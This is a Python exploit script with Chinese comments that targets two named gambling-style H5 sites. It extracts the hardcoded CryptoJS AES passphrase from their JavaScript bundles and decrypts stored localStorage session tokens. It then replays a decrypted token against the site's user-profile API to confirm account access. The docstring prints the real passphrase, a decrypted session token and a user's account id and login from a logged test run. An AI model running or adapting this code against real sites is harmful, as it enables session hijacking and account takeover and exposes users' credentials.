#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
9ytg19.com / h5.9yyl9.com 前端硬编码 AES 口令 → 离线解密 localStorage 会话凭据
================================================================================
背景
----
目标 H5 前端的 localStorage 封装（入口 bundle，形如 /assets/C176ml6v.js）：

    ha = "djmJEi7PYFSqvuMA0GHdcVwr"                       // 硬编码口令（本构建）
    ya = {
      setItem(e, t) { const a = CryptoJS.AES.encrypt(t, ha).toString();
                      localStorage.setItem(e, a); "token"===e && clearCookie() },
      getItem(e)   { const t = localStorage.getItem(e); if (!t) return null;
                     try { return CryptoJS.AES.decrypt(t, ha).toString(CryptoJS.enc.Utf8) }
                     catch(a) { return null } },
      removeItem(e){ localStorage.removeItem(e); "token"===e && clearCookie() }
    }

CryptoJS.AES.encrypt(plain, passphrase) 未传 IV 时：
  - KDF  = OpenSSL EVP_BytesToKey(MD5, salt8, 1 round)
  - 密文 = "Salted__" + salt(8) + AES-256-CBC(PKCS7(plain))
  - 输出 = base64(上述字节)
因此 openssl 一行即可解，只要带 -md md5。

判据（四条同时成立）
--------------------
1. bundle 里存在 16~40 字符明文口令，且用于 CryptoJS.AES.encrypt(x, 口令)，无 IV 参数
2. 密文 base64 -d 后前 8 字节 == b"Salted__"
3. 用该口令离线解出可读 UTF-8（token 为纯串，其余为 JSON）
4. 解出的 token 打 /api/platform/user/profile/v2.0/info 返回 code:200 + 用户对象，
   且无 token / token:1 返回 code:4001（三态对照）

实测（2026-11-09，task#170 / finding_id=752）
---------------------------------------------
token 密文 : U2FsdGVkX1/QKG4E8uIzfvtcO1ghkN3BaOPVttCSa46YqSAQu2IuF2FyoRCiWCKhDcS0fL52L13dZ8HPQCzg1A==
salt       : d0286e04f2e2337e
明文 token : 0a011bc23dfc4f8382f0cf31e7e18269
profile    : 200 / 1516B  {"code":200,...,"data":{"id":963090,"user_login":"qa170142156","tenant_id":1082,"currency":"USDT",...}}
对照       : 无 token → 200/82B code:4001 ; token:1 → 200/79B code:4001

依赖：pip install pycryptodome requests
"""
import argparse
import base64
import hashlib
import json
import os
import re
import sys

try:
    from Crypto.Cipher import AES
    from Crypto.Util.Padding import pad, unpad
except ImportError:
    sys.exit("需要 pycryptodome: pip install pycryptodome")


# ---------------------------------------------------------------- crypto core
def evp_bytes_to_key(passphrase: bytes, salt: bytes, klen: int = 32, ivlen: int = 16):
    """OpenSSL EVP_BytesToKey（MD5、1 轮），等价 CryptoJS 无 IV 时的密钥派生。"""
    d, prev = b"", b""
    while len(d) < klen + ivlen:
        prev = hashlib.md5(prev + passphrase + salt).digest()
        d += prev
    return d[:klen], d[klen:klen + ivlen]


def decrypt_cryptojs(b64_cipher: str, passphrase: str) -> str:
    raw = base64.b64decode(b64_cipher.strip())
    if raw[:8] != b"Salted__":
        raise ValueError("不是 CryptoJS/OpenSSL salted 格式（前 8 字节非 'Salted__'）")
    salt = raw[8:16]
    key, iv = evp_bytes_to_key(passphrase.encode(), salt)
    pt = AES.new(key, AES.MODE_CBC, iv).decrypt(raw[16:])
    return unpad(pt, 16).decode("utf-8")


def encrypt_cryptojs(plain: str, passphrase: str) -> str:
    """复刻 CryptoJS.AES.encrypt(plain, passphrase).toString()。"""
    salt = os.urandom(8)
    key, iv = evp_bytes_to_key(passphrase.encode(), salt)
    ct = AES.new(key, AES.MODE_CBC, iv).encrypt(pad(plain.encode(), 16))
    return base64.b64encode(b"Salted__" + salt + ct).decode()


# ---------------------------------------------------------------- helpers
UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36")


def http_get(url: str, headers=None, timeout=20) -> str:
    import requests
    s = requests.Session()
    s.trust_env = False
    h = {"User-Agent": UA}
    if headers:
        h.update(headers)
    r = s.get(url, headers=h, timeout=timeout, verify=False)
    r.raise_for_status()
    return r.text


def find_key(host: str):
    """零凭据静态找口令：抓首页 → 逐个入口 JS grep CryptoJS.AES.encrypt 封装。"""
    import requests
    host = host.rstrip("/")
    s = requests.Session()
    s.trust_env = False
    idx = s.get(host + "/", headers={"User-Agent": UA}, timeout=20, verify=False).text
    srcs = re.findall(r'src="([^"]+\.js[^"]*)"', idx)
    print(f"[*] 入口 JS: {srcs}")
    candidates = []
    for src in srcs:
        url = src if src.startswith("http") else host + src
        try:
            js = s.get(url, headers={"User-Agent": UA}, timeout=30, verify=False).text
        except Exception as e:
            print(f"    [-] {src} 拉取失败: {e}")
            continue
        for m in re.finditer(r'CryptoJS\.AES\.encrypt\(\s*[A-Za-z_$][\w$]*\s*,\s*([A-Za-z_$][\w$]*)\s*\)', js):
            var = m.group(1)
            km = re.search(re.escape(var) + r'\s*=\s*"([^"]{12,64})"', js)
            if km:
                candidates.append((src, var, km.group(1)))
                print(f"    [+] {src}: 口令变量 {var} = {km.group(1)!r}")
        # 兜底：直接扫形如 ha="..." 的常量
        if not candidates:
            for km in re.finditer(r'\b([A-Za-z_$][\w$]{1,3})\s*=\s*"([A-Za-z0-9+/=]{16,40})"', js):
                if "CryptoJS.AES" in js and km.group(2) in js:
                    print(f"    [?] 可疑常量 {km.group(1)} = {km.group(2)!r}（需人工确认）")
    return candidates


def load_dump(path: str) -> dict:
    """支持 {"token":"...","loginTime":"..."} 或浏览器 copy(JSON.stringify(localStorage)) 的结果。"""
    with open(path, "r", encoding="utf-8") as f:
        txt = f.read()
    data = json.loads(txt)
    if not isinstance(data, dict):
        raise ValueError("dump 应为 JSON 对象")
    return data


def verify_profile(base: str, token: str):
    import requests
    s = requests.Session()
    s.trust_env = False
    url = base.rstrip("/") + "/api/platform/user/profile/v2.0/info"
    out = {}
    for label, hdr in (("no-token", {}), ("token:1", {"token": "1"}), ("decrypted", {"token": token})):
        try:
            r = s.get(url, headers={"User-Agent": UA, **hdr}, timeout=20, verify=False)
            out[label] = {"http": r.status_code, "bytes": len(r.content), "body": r.text[:400]}
            print(f"[{label}] http={r.status_code} bytes={len(r.content)} {r.text[:200]}")
        except Exception as e:
            print(f"[{label}] ERROR {e}")
    return out


# ---------------------------------------------------------------- main
def main():
    ap = argparse.ArgumentParser(description="CryptoJS localStorage AES 离线解密 / 凭据验证")
    sub = ap.add_subparsers(dest="cmd", required=True)

    p_find = sub.add_parser("find", help="零凭据从入口 bundle 找硬编码口令")
    p_find.add_argument("--host", required=True, help="如 https://h5.9yyl9.com")

    p_dec = sub.add_parser("dec", help="解密单个密文或整份 localStorage dump")
    p_dec.add_argument("-k", "--key", required=True, help="CryptoJS passphrase")
    p_dec.add_argument("-v", "--value", help="单个密文（base64）")
    p_dec.add_argument("--json", help="localStorage dump 文件（JSON 对象，值为密文）")
    p_dec.add_argument("--verify", help="可选：用解出的 token 打 profile 做三态对照，如 https://h5.9yyl9.com")

    p_enc = sub.add_parser("enc", help="按同格式加密（写回 localStorage / 自测）")
    p_enc.add_argument("-k", "--key", required=True)
    p_enc.add_argument("-v", "--value", required=True)

    a = ap.parse_args()

    if a.cmd == "find":
        res = find_key(a.host)
        if not res:
            print("[-] 未找到；确认入口 JS 不是主 bundle，或口令用了字符串拼接")
        return

    if a.cmd == "enc":
        print(encrypt_cryptojs(a.value, a.key))
        return

    # dec
    if a.value:
        print(decrypt_cryptojs(a.value, a.key))
        return

    data = load_dump(a.json)
    dec = {}
    for k, v in data.items():
        try:
            dec[k] = decrypt_cryptojs(v, a.key)
            print(f"[+] {k} = {dec[k]}")
        except Exception as e:
            print(f"[-] {k} 解密失败: {e}（该项可能为明文，如 ring_debug）")

    if a.verify:
        tok = dec.get("token")
        if not tok:
            print("[-] dump 里没有 token，跳过 verify")
            return
        verify_profile(a.verify, tok)


if __name__ == "__main__":
    main()